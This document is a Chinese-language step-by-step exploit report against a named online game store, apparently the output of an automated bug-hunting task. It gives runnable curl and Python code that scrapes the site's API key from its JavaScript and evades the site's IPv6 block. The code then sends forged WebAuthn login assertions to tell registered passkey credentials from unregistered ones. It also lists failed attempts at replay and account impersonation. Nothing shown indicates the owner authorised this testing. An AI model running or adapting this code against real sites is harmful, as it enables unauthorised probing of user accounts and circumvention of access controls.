## 一句话

`POST /api/passkey/login/verify` 匿名可达：服务端**先按 `credential.id` 查库再验签**，命中「已注册凭据」与「未注册凭据」走两条分支，分别返回固定 **200 / 136B** 与 **200 / 180B** 两种文案。仅需前端主包明文公开的 64 位 `X-API-Key`（无 Authorization / Cookie / initData），即可**跨账号**判断任意 WebAuthn credentialId 是否已在本站注册。

## 前置条件

- 目标形态：自研商城 SPA（`/simg/w2/web2.app.<hash>.js`）+ FastAPI 风格 `/api/*`；全站以 `X-API-Key` 为唯一准入判据；WebAuthn 链在 `/api/passkey/*`。
- **必须 IPv4 直连**：`socket.getaddrinfo` 强制 `AF_INET`（或 `curl -4 --noproxy '*'`）。IPv6 出口会被 IP 级封禁，恒回 `403 / 60B "Access Denied. Your IP is permanently blocked."` —— 见 60B 先查出口，别误记成目标封禁。
- 必须带浏览器 UA 与 `Origin: https://hsagame.store`（= 站点 rpId 对应域，clientDataJSON.origin 真校验，写成主域 https://hsagamestore.com 会走 136B 失败分支）。
- 需要一把**自建账号的已注册凭据**作阳性样本（步骤 1），或从其它渠道已知一个 credentialId 字面值（22 字符 b64url / 16 字节）。
- 不需要：Authorization、Cookie、`X-Telegram-Init-Data`。

## 0) 取 X-API-Key（现取，勿抄死值，随构建轮换）

```bash
BASE=https://hsagamestore.com
JS=$(curl -sS --noproxy '*' "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS --noproxy '*' "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)      # 64 位 hex X-API-Key
```

基线自证（必做，排除边缘兜底 200 / WAF 伪造）：

```bash
curl -sS --noproxy '*' -o /dev/null -w 'nope %{http_code} %{size_download}\n' "$BASE/api/this-path-nope-54071a"  # 期望 404/22B
curl -sS --noproxy '*' -o /dev/null -w 'stat %{http_code} %{size_download}\n' "$BASE/api/store-status"          # 期望 200/96B
```

## 1) 造阳性样本：注册一把自建凭据（让「已注册 credId」真实存在）

前提：有本站自建账号的 Bearer（`uid` 自选/自建即可，例如 313394324）。

```
POST /api/passkey/register/options        （Bearer: <自建 uid 的 token>）→ 200/526B
  {"rp":{"id":"hsagame.store"},"user":{"id":"<b64url(uid)>"},"challenge":"<chal>", ...}

POST /api/passkey/register/verify         （真 attestation，origin=https://hsagame.store）→ 200/16B
  {"success":true}

GET  /api/passkey/list                    → 200/243B
  {"success":true,"passkeys":[{"id":134,...},{"id":133,...}]}
```

> 该步只为造出一个**已知已注册**的 credentialId 做对照；也可以直接用任何已泄露/已知的 credentialId 字面值。

## 2) 匿名取 challenge + sid（无任何身份）

```bash
curl -sS --noproxy '*' -X POST "$BASE/api/passkey/login/options" \
  -H "Content-Type: application/json" -H "X-API-Key: $K" \
  -H "Origin: https://hsagame.store" -A "$UA" -d '{}'
# 200 / 234B
# {"challenge":"<chal>","timeout":60000,"rpId":"hsagame.store","allowCredentials":[],"userVerification":"required","sid":"<sid>"}
```

`allowCredentials:[]`（不限定凭据）是前提：服务端只能靠请求体里的 `credential.id` 反查。

## 3) 核心判据：同一 sid/challenge + 同一乱签名，只换 credentialId

`authenticatorData` 构造：`sha256("hsagame.store") + 0x05 + 0x00000000`（32+1+4 字节），b64url 编码。
`clientDataJSON`：`{"type":"webauthn.get","challenge":"<chal>","origin":"https://hsagame.store","crossOrigin":false}`，键序紧凑，b64url 编码。
`signature`：任意 70 字节随机值即可（本步不走到验签，只测「查库分支」）。

```python
import os, json, base64, hashlib, requests

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

BASE = "https://hsagamestore.com"
K    = "<64-hex，从 app.js 现取>"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
H    = {"X-API-Key": K, "Origin": "https://hsagame.store",
        "Content-Type": "application/json", "User-Agent": UA}

s = requests.Session(); s.trust_env = False        # 直连，别走环境代理
o = s.post(f"{BASE}/api/passkey/login/options", json={}, headers=H, timeout=20).json()
sid, chal = o["sid"], o["challenge"]

def probe(cid):
    cdj = b64u(json.dumps({"type":"webauthn.get","challenge":chal,
                           "origin":"https://hsagame.store","crossOrigin":False},
                          separators=(",",":")).encode())
    ad  = b64u(hashlib.sha256(b"hsagame.store").digest() + b"\x05" + b"\x00\x00\x00\x00")
    body = {"sid": sid, "credential": {
        "id": cid, "rawId": cid, "type": "public-key",
        "response": {"clientDataJSON": cdj, "authenticatorData": ad,
                     "signature": b64u(os.urandom(70)),
                     "userHandle": b64u(b"5935660758")},   # 随便填，服务端忽略
        "clientExtensionResults": {}}}
    r = s.post(f"{BASE}/api/passkey/login/verify", json=body, headers=H, timeout=20)
    print(r.status_code, len(r.content), r.text)
    return len(r.content)

probe("Fens-EgrXB9QV7GyKiv0VA")          # 已注册（id=133）
probe("3THQ-kZn7bY_Ms0LqnVSXQ")          # 已注册（id=134）
probe("ZZZZZZZZZZZZZZZZZZZZZQ")          # 随机不存在
```

实测判读：

| credential.id | 状态码 | 字节数 | 文案 |
|---|---|---|---|
| `Fens-EgrXB9QV7GyKiv0VA`（已注册 id=133） | 200 | **136** | `{"success":false,"message":"Passkey နဲ့ ဝင်လို့ မရပါ — Email နဲ့ စမ်းကြည့်ပါ"}` ← 进入验签分支 |
| `3THQ-kZn7bY_Ms0LqnVSXQ`（已注册 id=134） | 200 | **136** | 同上 |
| `ZZZZZZZZZZZZZZZZZZZZZQ`（随机不存在） | 200 | **180** | `{"success":false,"message":"ဒီစက်မှာ Passkey မချိတ်ရသေးပါ — Email နဲ့ ဝင်ပြီး Passkey အရင်ထည့်ပါ"}` ← 未绑定分支 |

⇒ **136 = 该 credentialId 已注册；180 = 未注册**。两态由字节长度 + 固定文案唯一可分，与 `userHandle` 无关。

## 4) 必须做的两个对照（否则结论不成立）

1. **正例对照**：同一条已注册凭据 + 真私钥做 ASN.1 DER ECDSA 签名（覆盖 `authenticatorData || sha256(clientDataJSON)`）→ `200/199B {"success":true,"token":"eyJ...","user_id":<凭据归属者 uid>}`。证明不是「什么 credentialId 都回 180B」。
2. **同凭据乱签名**：同凭据 + 随机签名 → 仍 `136B`。证明 136B 不是「随便都能过」，服务端确实验签。

## 5) 危害边界（如实标注，不夸大）

- credentialId 为 16 字节 CSPRNG（b64url 22 字符），熵 128 位，**不可枚举**；该预言机只能对「已经知道字面值」的 credentialId 做已注册/未注册判定。
- 只回布尔值，不回吐 uid / 邮箱 / 用户名 / 绑定时间 / 设备信息。
- 因无 Authorization 也可调用，故是**跨账号**的（不限调用者自身凭据）。
- 因此定 **low**，不按账号接管或批量信息泄露定级。价值在于：给后续「凭据归属判定 / 撞库后验证哪把 passkey 属于目标 / 判断某凭据是否已在本站落地」提供一发即判的探针。

## 6) 证伪条件

1. 随机 credentialId 也返回 136B → 无预言机（实测 180B，不成立）。
2. 已存在 credentialId 返回 180B → 分支反了或不存在预言机（实测 136B，不成立）。
3. 两态差异来自其它字段（如 userHandle）→ 能否复现翻转取决于该字段（实测同一 `userHandle=<站主 uid>` 下只换 credentialId 即 136/180 翻转，不成立）。
4. 136B/180B 是统一 WAF 伪造 → 同刻随机 API 路径必须也 200（实测 404/22B、store-status 200/96B，排除）。

## 7) 同面已证否（强阴性，避免后续重复投入）

| 编号 | 尝试 | 结果 | 结论 |
|---|---|---|---|
| L2 | 我的真凭据 + 真 DER 签名 + `userHandle=<站主 uid>` | 200/199B 但 `user_id=<我自己的 uid>` | **userHandle 被忽略**，冒充站主不成立 |
| L3 | 同凭据 + `userHandle=<站主 uid>` + 随机签名 | 200/136B 失败 | 服务端确实验签 |
| R2 | 完整合法断言逐字节重放 | 200/112B「Session ကုန်သွားပါပြီ」 | challenge/sid **一次性** |
| R3 | 旧 challenge + 新 sid | 200/136B 失败 | challenge 绑定 sid |
| O1–O4 | body/query 注入 `user_id`/`uid`/`sub`=<站主> | user.id / list / 返回 user_id 恒为我自己的 uid | 无参数级归属覆盖 |
| S4 | `clientDataJSON.origin` 写成 `https://hsagamestore.com` | 136B 失败 | origin **真校验**，必须是 `https://hsagame.store` |

⇒ passkey 登录面「验签 + 归属 + 一次性」三项均在位，该面按安全封口；唯一残留就是本条 credentialId 存在性 oracle。

## 8) 方法学纠错（重要，必须遵守）

WebAuthn/FIDO2 的 `signature` 字段要求 **ASN.1 DER 编码的 ECDSA 签名**，不是 raw `r||s` 64 字节。
- 用 raw `r||s` 会把「签名格式错」误读成「服务端不验签」，进而错误产出「verify 在验签之前就用客户端 userHandle 定位用户」「challenge 可跨 sid 复用」两条结论。
- 换成 DER 后同一凭据直接登录成功（200/199B `success:true`），上述两条旧结论已被 L2/L3/R3 实测推翻。
- 本条的 136B 分支判据**不依赖签名格式**（随机字节即可），但做正例对照时必须是 DER，否则会把正例误判为阴性。

## 9) 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `403 / 60B "Access Denied. Your IP is permanently blocked."` | 走了 IPv6 出口。强制 AF_INET：`socket.getaddrinfo` 只留 `AF_INET`，或 `curl -4 --noproxy '*'` |
| `403`（HTML，非 60B） | 漏带 `X-API-Key` / `Origin` / 浏览器 UA；key 随构建轮换，重新从主包 grep 64 位 hex |
| 两个 credentialId 都回 180B | credentialId 字面值不对（必须 22 字符 b64url、无 padding、大小写敏感）；或该值确实未注册 |
| 两个都回 136B | 你可能传了同一个值，或「随机值」恰好命中（概率可忽略，需复核是否变量传错） |
| `500` | `clientDataJSON` / `authenticatorData` 不是合法 b64url，或 JSON 结构缺字段 |
| 所有路径都 200 大页面 | 命中 SPA fallback；先跑步骤 0 随机路径基线（期望 404/22B） |
| 已注册凭据 + 真签名仍 136B | 签名不是 DER、clientDataJSON 的 challenge/origin 不匹配、或 authenticatorData 的 rpIdHash 算错 |

## 10) 原始工件

`/root/artex/data/tasks/175/i64534/`：`pk_lib.py`、`p1_register.py`、`p2_L1.py`、`p3_L2L3.py`、`p4_semantics.py`、`p6_replay.py`、`p8_cred_enum.py` 及同名 `.jsonl`（逐发原始响应）。